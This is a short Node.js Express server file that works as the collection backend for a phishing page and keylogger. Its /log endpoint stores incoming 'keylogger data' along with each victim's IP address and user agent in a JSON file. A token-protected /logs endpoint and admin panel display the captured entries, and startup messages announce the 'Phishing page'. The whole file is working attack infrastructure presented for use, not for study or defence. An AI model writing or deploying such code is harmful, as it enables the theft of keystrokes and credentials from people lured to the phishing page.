// server.js
const express = require('express');
const fs = require('fs');
const path = require('path');
const app = express();
const PORT = 3000;

// Middleware
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

// Logs file path
const LOGS_PATH = path.join(__dirname, 'logs.json');

// Helper: read / write logs
function readLogs() {
  if (!fs.existsSync(LOGS_PATH)) return [];
  const raw = fs.readFileSync(LOGS_PATH, 'utf8');
  return JSON.parse(raw);
}

function writeLogs(logs) {
  fs.writeFileSync(LOGS_PATH, JSON.stringify(logs, null, 2));
}

// Receive keylogger data
app.post('/log', (req, res) => {
  const entry = {
    timestamp: new Date().toISOString(),
    ip: req.ip,
    userAgent: req.headers['user-agent'],
    ...req.body
  };
  const logs = readLogs();
  logs.push(entry);
  writeLogs(logs);
  console.log(' Log captured:', entry);
  res.sendStatus(200);
});

// Admin API: get all logs (protected by a simple token) 
const ADMIN_TOKEN = 'supersecretpaneltoken1234';
app.get('/logs', (req, res) => {
  if (req.query.token !== ADMIN_TOKEN) {
    return res.status(403).json({ error: 'Unauthorized' });
  }
  res.json(readLogs());
});

// Start server
app.listen(PORT, () => {
  console.log(` Phishing page running on http://localhost:${PORT}`);
  console.log(` Admin panel: http://localhost:${PORT}/admin.html?token=${ADMIN_TOKEN}`);
});